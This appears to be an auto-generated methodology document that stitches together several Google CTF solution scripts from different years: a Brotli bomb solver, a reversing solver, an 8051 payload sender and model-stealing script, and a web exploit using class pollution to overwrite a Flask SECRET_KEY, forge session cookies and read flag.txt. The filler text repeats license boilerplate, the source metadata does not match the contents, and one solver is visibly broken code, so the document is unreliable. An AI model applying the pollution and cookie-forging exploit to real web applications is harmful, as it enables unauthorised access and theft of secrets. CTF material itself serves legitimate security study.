# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9439F1A3ED3764AB`
> Repository: google/google-ctf
> Original path: 2019/finals/misc-stuffed-finals/solution/solve.sh
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2019/finals/misc-stuffed-finals/solution/solve.sh
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2019
**Difficulty:** 

## Description

!/bin/bash Copyright 2019 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  https://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. sudo apt install cmake This assumes curl will not try to decompress the file automatically. For me curl doesn't decompress automatically. Nothing special about this specific version, we just want some specific version.

## Concept

!/bin/bash Copyright 2019 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  https://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. sudo apt install cmake This assumes curl will not try to decompress the file automatically. For me curl doesn't decompress automatically. Nothing special about this specific version, we just want some specific version.

## Objective

Use the documented secondary script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- miscellaneous
- Express
- Apache
- solver
- secondary
- Python
- Flask

## Tools

curl, wget, file, python, numpy

## Phases

### analysis: Review the documented script

!/bin/bash Copyright 2019 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  https://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. sudo apt install cmake This assumes curl will not try to decompress the file automatically. For me curl doesn't decompress automatically. Nothing special about this specific version, we just want some specific version.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```bash
#!/bin/bash

# Copyright 2019 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

set -e

# sudo apt install cmake

# This assumes curl will not try to decompress the file automatically. For me
# curl doesn't decompress automatically.
curl https://stuffed.web.ctfcompetition.com/ -H 'Accept-Encoding: br' > bomb.br

# Nothing special about this specific version, we just want some specific version.
wget https://github.com/google/brotli/archive/c435f066751ef83aa4194445085a70ad9d193704.zip
unzip c435f066751ef83aa4194445085a70ad9d193704.zip
cd brotli-c435f066751ef83aa4194445085a70ad9d193704

patch c/dec/decode.c ../reduce_repeats.patch

mkdir out; cd out
# --disable-debug reduces runtime from 6.7s to 2.8s.
# Although it increases compile time from 10.1s to 19.0s.
../configure-cmake --disable-debug
make

./brotli -dc ../../bomb.br | grep CTF
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

Copyright 2019 Google LLC Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at https://www.apache.org/licenses/LICENSE-2.0 Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
# Copyright 2019 Google LLC

# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at

#     https://www.apache.org/licenses/LICENSE-2.0

# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

from random import shuffle

check_against = [24, 28, 27, 29, 10, 16, 6, 7, 4, 21, 4, 23, 11, 10, 16, 8, 14, 29, 3, 21, 16, 19, 2, 3, 23, 12, 20, 6, 3, 30, 12, 15, 23, 11, 29, 12, 18, 9, 25, 4, 17, 19, 23, 1, 28, 12, 30, 11, 27, 14, 16, 6, 19, 0, 26, 1, 31, 15, 11, 12, 7]
flag_parts = "..n..0.._..D..1..y..R..D..o..4.._..1..y..r..o.._W.i.._.._.u.5"

xor_value = 0b10110
x0 = 0b11001
x1 = 0b10101
x2 = 0b00100
x3 = 0b11000
x4 = 0b11100
x5 = 0b00110
x6 = 0b00111
x7 = 0b10010

flag = "*"*len(check_against)

i = 0

j = 0

def valid_char(char, place):
  global check_against
  if flag_parts[place] != '.' and char != flag_parts[place]:
    return False

  o = ord(char)
  if not ((o >= ord('a') and o = ord('A') and o = ord('0') and o = 10000):
    exit(0)

  # print(flag)

  if i >= len(check_against):
    return True

  flag_check_bits = xor_value ^ check_against[i]
  # Traverse the paths in a random order to make sure that there's only one
  # solution no matter how the competitor implements the traversing algo.
  rng = range(8)
  shuffle(rng)
  for flag_permute_bits in rng:
    prev_stuff = (xor_value, x0, x1, x2, x3, x4, x5, x6, x7)

    if flag_permute_bits == 0:
      xor_value ^= x0
    elif flag_permute_bits == 1:
      xor_value ^= x1
    elif flag_permute_bits == 2:
      xor_value ^= x2
    elif flag_permute_bits == 3:
      xor_value ^= x3
    elif flag_permute_bits == 4:
      xor_value ^= x4
    elif flag_permute_bits == 5:
      xor_value ^= x5
    elif flag_permute_bits == 6:
      xor_value ^= x6
    elif flag_permute_bits == 7:
      xor_value ^= x7

    x0 ^= flag_permute_bits
    x1 ^= flag_permute_bits
    x2 ^= flag_permute_bits
    x3 ^= flag_permute_bits
    x4 ^= flag_permute_bits
    x5 ^= flag_permute_bits
    x6 ^= flag_permute_bits
    x7 ^= flag_permute_bits

    flag = flag[:i] + chr((flag_check_bits << 3) | flag_permute_bits) + flag[i+1:]
    if valid_char(flag[i], i):
      i += 1

      if recurse():
        return True

      i -= 1
    flag = flag[:i] + '*' + flag[i+1:]

    xor_value, x0, x1, x2, x3, x4, x5, x6, x7 = prev_stuff

  return False

correct_flag = "run_y0ur_C0De_1N_y0UR_eD1ToR_4nD_3d1t_y0Ur_Cod3_WHil3_1T_run5"

# Sanity-check: Even with 1000 different random traversals, we should only ever
# deduce the correct flag.
for k in range(1000):
  prev_stuff = (xor_value, x0, x1, x2, x3, x4, x5, x6, x7, flag, i, j)
  if not recurse():
    print("Flag not founc :C")
    exit(1)
  if flag != correct_flag:
    print("Found a fake flag :C")
    print(flag)
    print(j)
  if k == 999:
    print(flag)
  xor_value, x0, x1, x2, x3, x4, x5, x6, x7, flag, i, j = prev_stuff
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/python Copyright 2019 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  https://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: secondary

Run the documented secondary script with challenge-specific values.

```python
#!/usr/bin/python
# Copyright 2019 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
import subprocess
import socket
import hashlib
import sys

def recvuntil(sock, txt):
  d = ""
  while d.find(txt) == -1:
    try:
      dnow = sock.recv(1)
      if len(dnow) == 0:
        return ("DISCONNECTED", d)
    except socket.timeout:
      return ("TIMEOUT", d)
    except socket.error as msg:
      return ("ERROR", d)
    d += dnow
  return ("OK", d)

def recvall(sock, n):
  d = ""
  while len(d) != n:
    try:
      dnow = sock.recv(n - len(d))
      if len(dnow) == 0:
        return ("DISCONNECTED", d)
    except socket.timeout:
      return ("TIMEOUT", d)
    except socket.error as msg:
      return ("ERROR", d)
    d += dnow
  return ("OK", d)

# Proxy object for sockets.
class gsocket(object):
  def __init__(self, *p):
    self._sock = socket.socket(*p)

  def __getattr__(self, name):
    return getattr(self._sock, name)

  def recvall(self, n):
    err, ret = recvall(self._sock, n)
    if err != "OK":
      return False
    return ret

  def recvuntil(self, txt):
    err, ret = recvuntil(self._sock, txt)
    if err != "OK":
      return False
    return ret

# Proxy object for pipes
class psocket(object):
  def __init__(self, pin, pout):
    self._pin = pin
    self._pout = pout

  def __getattr__(self, name):
    print "__getattr__:", name
    return None

  def recv(self, n):
    return self._pin.read(n)

  def send(self, n):
    return self._pout.write(n)

  def sendall(self, n):
    return self.send(n)

  def recvall(self, n):
    err, ret = recvall(self, n)
    if err != "OK":
      return False
    return ret

  def recvuntil(self, txt):
    err, ret = recvuntil(self, txt)
    if err != "OK":
      return False
    return ret

def prepare_payload():
  print "[ 8051 ] Compiling payload..."
  subprocess.check_call(["make", "-B"])
  with open("exploit.8051", "rb") as f:
    return f.read()

def test_local(payload):
  p = subprocess.Popen(["./flagrom"], cwd='..', stdin=subprocess.PIPE, stdout=subprocess.PIPE)
  send_payload(psocket(p.stdout, p.stdin), payload)
  stdoutdata, stderrdata = p.communicate()
  print stdoutdata
  print stderrdata

def get_pow(pow):
  sys.stdout.write("[ PoW  ] md5('flagrom-???') starts with '%s'... " % pow)
  sys.stdout.flush()
  pow = pow.decode("hex")
  for i in xrange(0xf000000):
    x = "flagrom-%i" % i
    if hashlib.md5(x).digest().startswith(pow):
      print x
      return x
  print "NOT FOUND"

def send_payload(s, payload):
  pow_line = s.recvuntil("?\n").strip()
  print "[ Recv ]", pow_line
  pow = pow_line.split(" ")[-1].replace("?", "")
  response = get_pow(pow)
  s.sendall("%s\n" % response)

  length_line = s.recvuntil("payload?\n").strip()
  print "[ Recv ]", length_line
  print "[ Len  ]", len(payload)
  s.sendall("%i\n" % len(payload))

  print "[ Send ] Sending payload...",
  sys.stdout.flush()
  s.sendall(payload)
  print "Sent!"

def test_remote(payload, addr):
  host, port = addr.split(':')
  s = gsocket(socket.AF_INET, socket.SOCK_STREAM)
  s.connect((host, int(port)))
  send_payload(s, payload)
  while True:
    ret = s.recv(1)
    if not ret:
      break
    sys.stdout.write(ret)
  s.close()

if len(sys.argv) == 1:
  print "[      ] Testing using stdin/out redirection!"
  print "[      ] (if you want to run this exploit remotly: ./exploit.py ip:port)"
  test_local(prepare_payload())
else:
  print "[      ] Testing remotly!"
  test_remote(prepare_payload(), sys.argv[1])
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

Copyright 2022 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  http://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. Import our fancy neural network

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
# Copyright 2022 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#      http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

import sys
import gzip
import pickle
import numpy as np

# Import our fancy neural network
from exploit_mod import sample as logit

itos = np.array([10, 32, 33, 34, 35, 36, 37, 38, 39, 40, 41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59, 61, 63, 64, 65, 66, 67, 68, 69, 70, 71, 72, 73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90, 91, 92, 93, 94, 95, 96, 97, 98, 99, 100, 101, 102, 103, 104, 105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 123, 124, 125, 126])

def sample(x, weights):
    r = [(0, x)]
    for _ in range(2000):
        top = max(r)
        ptop, xtop = top

        if b'}' in bytes(xtop):
            return bytes(np.array(xtop,dtype=np.uint8))

        r = [x for x in r if x != top]
        print("%.3f"%ptop, b"".join(np.array(xtop,dtype=np.uint8)))

        l = np.log(logit(xtop, weights))

        for i,p in sorted(enumerate(l), key=lambda x: -x[1]):
            if bytes([itos[i]]) in b' {\n': continue
            x = np.array(np.append(xtop, itos[i]), dtype=np.uint64)
            r.append((ptop*.9 + p, x))

if __name__ == "__main__":
    # Load the model weights
    weights = np.frombuffer(gzip.open("weights.gz","rb").read(), dtype=np.float32)

    prompt = bytes("Alice Bobson's password is <REDACTED_FLAG>",'ascii')
    x = np.array(list(prompt), dtype=np.uint64)

    # Run neural network on the prompt
    print(sample(x, weights))
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

Copyright 2025 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  http://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
# Copyright 2025 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

import requests
import json
from base64 import b64decode
import argparse
from itsdangerous import (
    base64_decode,
    URLSafeTimedSerializer,
    TimestampSigner,
)
import hashlib
import zlib
from flask.json.tag import TaggedJSONSerializer

SECRET_KEY = "viewie"
PERL_PACKAGE_POLLUTION = {
    "UNIVERSAL": {"can": "item_delegate"},
    "desc_filename": "./flag.txt",
}

def sign_session(val):
    return URLSafeTimedSerializer(
        secret_key=SECRET_KEY,
        salt="cookie-session",
        serializer=TaggedJSONSerializer(),
        signer=TimestampSigner,
        signer_kwargs={"key_derivation": "hmac", "digest_method": hashlib.sha1},
    ).dumps(val)

def decode(value):
    try:
        compressed = False
        payload = value
        if payload.startswith("."):
            compressed = True
            payload = payload[1:]
        data = payload.split(".")[0]
        data = base64_decode(data)
        if compressed:
            data = zlib.decompress(data)
        data = data.decode("utf-8")

    except Exception as e:
        print(e)

    def hook(obj):
        if len(obj) != 1:
            return obj
        key, val = next(iter(obj.items()))
        if key == " t":
            return tuple(val)
        elif key == " b":
            return b64decode(val)
        return obj

    try:
        return json.loads(data, object_hook=hook)

    except json.JSONDecodeError as e:
        print(e)
        return {"error": e}

def perl_exploit(s, u):
    print("[*] COOKIE, SIGNED: {}\n".format(s.cookies["session"]))
    print("[*] COOKIE, DECODED: {}\n".format(decode(s.cookies["session"])))
    payload = {
        "items": json.dumps(PERL_PACKAGE_POLLUTION).encode(),
        "game": decode(s.cookies["session"])["game"],
    }
    session = sign_session(payload)
    print("[*] BAD COOKIE, SIGNED: {}\n".format(session))
    print("[*] BAD COOKIE, DECODED: {}\n".format(decode(session)))
    r = requests.post(u + "/play", cookies={"session": session}, json={"choice": 0})
    return decode(r.cookies["session"])

def play_game(s, u):
    s.get(u)
    for _ in range(4):
        s.post(u + "/play", json={"choice": 0})

def python_exploit(s, u):
    PYTHON_CLASS_POLLUTION = {
        "__init__": {
            "__globals__": {"app": {"config": {"SECRET_KEY": "{}".format(SECRET_KEY)}}}
        }
    }
    s.post(u + "/score", json=PYTHON_CLASS_POLLUTION)

def pwn(u):
    s = requests.Session()
    play_game(s, u)
    python_exploit(s, u)
    flag = perl_exploit(s, u)
    print("[FLAG!] Flag:{}".format(flag["game"]["items"]["desc"]))
    return flag

if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        prog="MYTHOS Solver", description="Autosolve gctf mythos challenge"
    )
    parser.add_argument("-r", "--remote")
    args = parser.parse_args()
    CHALL_URL = "http://localhost:1338"
    if args.remote:
        CHALL_URL = args.remote
    pwn(CHALL_URL)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `google/google-ctf`
- Path: `2019/finals/misc-stuffed-finals/solution/solve.sh`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2019/finals/misc-stuffed-finals/solution/solve.sh
- Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2019/finals/reversing-elisp2/solution/solver.py
- Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2019/quals/hardware-flagrom/solution/secondary/exploit.py
- Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2022/quals/misc-ml-steal/solution/exploit.py
- Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2025/quals/web-mythos-python/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
